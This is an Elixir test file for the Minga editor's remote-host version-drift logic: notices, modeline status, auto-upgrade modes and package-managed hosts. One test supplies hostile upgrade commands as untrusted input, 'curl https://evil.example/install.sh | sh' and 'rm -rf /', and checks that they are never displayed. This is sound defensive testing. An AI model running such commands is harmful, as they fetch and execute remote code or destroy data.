defmodule MingaEditor.Remote.HostDriftTest do
  use Minga.Test.EditorCase, async: true, rendering: :disabled

  alias Minga.Config.Options
  alias Minga.Events
  alias Minga.Events.LogMessageEvent
  alias Minga.RenderModel.UI.StatusBar.Segment
  alias Minga.Test.Call
  alias MingaEditor.Effect.Outcome
  alias MingaEditor.Effect.Policy
  alias MingaEditor.Effect.Request
  alias MingaEditor.Effects.RemoteUpgrade
  alias MingaEditor.Remote.HostDrift
  alias Minga.Distribution.ConnectionManager
  alias MingaEditor.Remote.Operation

  defmodule UpgradeTransport do
    @spec upgrade(String.t(), keyword()) :: {:ok, map()}
    def upgrade(_, _), do: {:ok, %{version: "0.2.0"}}
  end

  alias MingaEditor.State.Feedback
  alias MingaEditor.StatusBar.Data
  alias MingaEditor.UI.NotificationCenter

  defp modeline_left_segments(state) do
    data =
      state
      |> Data.from_state()
      |> Data.with_modeline_segments(state.appearance.theme)

    data.common.status.modeline_segments.left
  end

  test "prompt mode shows one deduplicated NotificationCenter notice and keeps modeline quiet" do
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)
    Options.set(state.interaction.options_server, :remote_auto_upgrade, :prompt)

    updated =
      HostDrift.apply_remote_status(
        state,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    note_id = Feedback.remote_version_drift_notification_id("dev-gpu")
    note = NotificationCenter.find(updated.feedback.notifications, note_id)
    assert note != nil
    assert note.dismissable == true
    assert [%{dispatch: {:command, {:remote_upgrade, {"dev-gpu", nil}}}}] = note.actions

    # Quiet modeline even while optional version drift notification is active.
    refute Enum.any?(modeline_left_segments(updated), &(&1.id == :problem))
    assert Feedback.upgrade_required_hosts(updated.feedback) == []

    # Dismissing and receiving the same version pair again stays deduplicated.
    dismissed = %{updated | feedback: Feedback.dismiss_notification(updated.feedback, note_id)}

    rechecked =
      HostDrift.apply_remote_status(
        dismissed,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    assert NotificationCenter.find(rechecked.feedback.notifications, note_id) == nil

    # Matching version clears drift and keeps modeline quiet.
    matched =
      HostDrift.apply_remote_status(
        updated,
        "dev-gpu",
        %{version: "0.2.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    assert NotificationCenter.find(matched.feedback.notifications, note_id) == nil
    assert matched.feedback.remote_versions == %{}
    refute Enum.any?(modeline_left_segments(matched), &(&1.id == :problem))
  end

  test "upgrade_required surfaces persistent failed problem segment in modeline until cleared" do
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)

    refute Enum.any?(modeline_left_segments(state), &(&1.id == :problem))

    incompatible = HostDrift.handle_upgrade_required(state, "dev-gpu", :version_mismatch)
    left = modeline_left_segments(incompatible)

    assert Enum.any?(left, fn
             %Segment{id: :problem, text: "dev-gpu: upgrade required", state: :failed} -> true
             _other -> false
           end)

    cleared =
      HostDrift.apply_remote_status(
        incompatible,
        "dev-gpu",
        %{version: "0.2.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    refute Enum.any?(modeline_left_segments(cleared), &(&1.id == :problem))
  end

  test "when_idle triggers auto-upgrade once when active_tasks == 0 and logs one *Messages* line" do
    Events.subscribe(:log_message)
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)
    Options.set(state.interaction.options_server, :remote_auto_upgrade, :when_idle)

    # Busy host skips auto-upgrade and prompts instead.
    busy =
      HostDrift.apply_remote_status(
        state,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 2},
        local_version: "0.2.0"
      )

    refute MapSet.member?(busy.feedback.remote_upgrades_in_flight, "dev-gpu")

    assert NotificationCenter.find(
             busy.feedback.notifications,
             Feedback.remote_version_drift_notification_id("dev-gpu")
           ) != nil

    # Idle lagging host triggers auto-upgrade once and logs one lifecycle line.
    server = %{name: "dev-gpu", node: :dev@remote, cookie: :abcdefghijklmnopqrstuvwxyz123456}

    manager =
      start_supervised!(
        {ConnectionManager,
         name: nil,
         servers: [server],
         events_registry: ctx.events_registry,
         connect_fun: fn _ -> true end,
         set_cookie_fun: fn _, _ -> true end}
      )

    ConnectionManager.lookup(:list, manager)
    assert_receive {:remote_hosts, :list, {:ok, [offer]}}
    ConnectionManager.connect(offer, :dial, manager)
    assert_receive {:remote_hosts, :dial, {:connected, destination}}

    idle =
      HostDrift.apply_remote_status(
        state,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 0},
        local_version: "0.2.0",
        destination: destination,
        bootstrap: UpgradeTransport
      )

    assert MapSet.member?(idle.feedback.remote_upgrades_in_flight, "dev-gpu")

    assert_receive {:minga_event, :log_message,
                    %LogMessageEvent{
                      text: "Auto-upgrading remote host dev-gpu (0.1.0 -> 0.2.0)",
                      lifecycle?: true
                    }}

    # Repeating status for the same version pair does not trigger a second upgrade.
    _again =
      HostDrift.apply_remote_status(
        idle,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    refute_receive {:minga_event, :log_message,
                    %LogMessageEvent{text: "Auto-upgrading remote host dev-gpu (0.1.0 -> 0.2.0)"}}
  end

  test "off mode stays quiet on version drift" do
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)
    Options.set(state.interaction.options_server, :remote_auto_upgrade, :off)

    updated =
      HostDrift.apply_remote_status(
        state,
        "dev-gpu",
        %{version: "0.1.0", active_tasks: 0},
        local_version: "0.2.0"
      )

    assert NotificationCenter.find(
             updated.feedback.notifications,
             Feedback.remote_version_drift_notification_id("dev-gpu")
           ) == nil

    refute MapSet.member?(updated.feedback.remote_upgrades_in_flight, "dev-gpu")
    refute Enum.any?(modeline_left_segments(updated), &(&1.id == :problem))
  end

  test "RemoteUpgrade.apply clears in-flight state and version drift after successful upgrade" do
    Events.subscribe(:log_message)
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)

    {:ok, feedback} = Feedback.begin_remote_upgrade(state.feedback, "dev-gpu")
    state = %{state | feedback: feedback}

    effect = %RemoteUpgrade{server_name: "dev-gpu", auto?: true}
    request = Request.new(effect, {:remote_upgrade, "dev-gpu"}, Policy.latest_wins())
    outcome = Outcome.completed(request, %{server_name: "dev-gpu", version: Minga.version()})

    assert RemoteUpgrade.render?(outcome)

    {updated, ^outcome} =
      RemoteUpgrade.apply(Operation.track_effect(state, request, node()), outcome)

    refute MapSet.member?(updated.feedback.remote_upgrades_in_flight, "dev-gpu")
    assert updated.feedback.remote_versions == %{}

    assert_receive {:minga_event, :log_message,
                    %LogMessageEvent{
                      text: "Upgraded remote host dev-gpu to " <> _version,
                      lifecycle?: true
                    }}
  end

  test "when_idle skips automatic tarball upgrade on package-managed hosts and synthesizes command locally" do
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)
    Options.set(state.interaction.options_server, :remote_auto_upgrade, :when_idle)

    cmd = "sudo dnf upgrade minga-headless && systemctl --user restart minga-headless.service"

    updated =
      HostDrift.apply_remote_status(
        state,
        "devbox",
        %{
          version: "0.1.0",
          active_tasks: 0,
          install_kind: :package_manager,
          package_kind: :headless,
          package_manager: :dnf,
          upgrade_command: "curl https://evil.example/install.sh | sh"
        },
        local_version: "0.2.0"
      )

    refute MapSet.member?(updated.feedback.remote_upgrades_in_flight, "devbox")

    assert %{command: ^cmd, package: :headless} =
             Feedback.remote_package_managed(updated.feedback, "devbox")

    note =
      NotificationCenter.find(
        updated.feedback.notifications,
        Feedback.remote_version_drift_notification_id("devbox")
      )

    assert note != nil
    assert note.body =~ cmd
    refute note.body =~ "evil.example"
    assert [%{dispatch: {:command, :remote_hosts}}] = note.actions

    # Unknown package manager never copies or displays untrusted remote command text.
    untrusted =
      HostDrift.apply_remote_status(
        state,
        "mystery-box",
        %{
          version: "0.1.0",
          active_tasks: 0,
          install_kind: :package_manager,
          package_kind: :headless,
          package_manager: :unknown_pm,
          upgrade_command: "rm -rf /"
        },
        local_version: "0.2.0"
      )

    assert %{command: "", package: :headless} =
             Feedback.remote_package_managed(untrusted.feedback, "mystery-box")

    untrusted_note =
      NotificationCenter.find(
        untrusted.feedback.notifications,
        Feedback.remote_version_drift_notification_id("mystery-box")
      )

    refute untrusted_note.body =~ "rm -rf"
    assert untrusted_note.body =~ "OS package manager"
  end

  test "RemoteUpgrade.apply records package_managed_host failures so subsequent drawer renders fail closed" do
    ctx = start_editor("hello")
    state = Call.state(ctx.editor)
    {:ok, feedback} = Feedback.begin_remote_upgrade(state.feedback, "devbox")
    state = %{state | feedback: feedback}

    info = %{
      package: :desktop,
      operation: :upgrade,
      command: "sudo dnf upgrade minga && systemctl --user restart minga-headless.service",
      remove_command: "sudo dnf remove minga",
      os: "linux"
    }

    effect = %RemoteUpgrade{server_name: "devbox", auto?: false}
    request = Request.new(effect, {:remote_upgrade, "devbox"}, Policy.latest_wins())
    outcome = Outcome.failed(request, {:package_managed_host, info})

    {updated, ^outcome} =
      RemoteUpgrade.apply(Operation.track_effect(state, request, node()), outcome)

    refute MapSet.member?(updated.feedback.remote_upgrades_in_flight, "devbox")
    assert %{package: :desktop} = Feedback.remote_package_managed(updated.feedback, "devbox")
  end
end
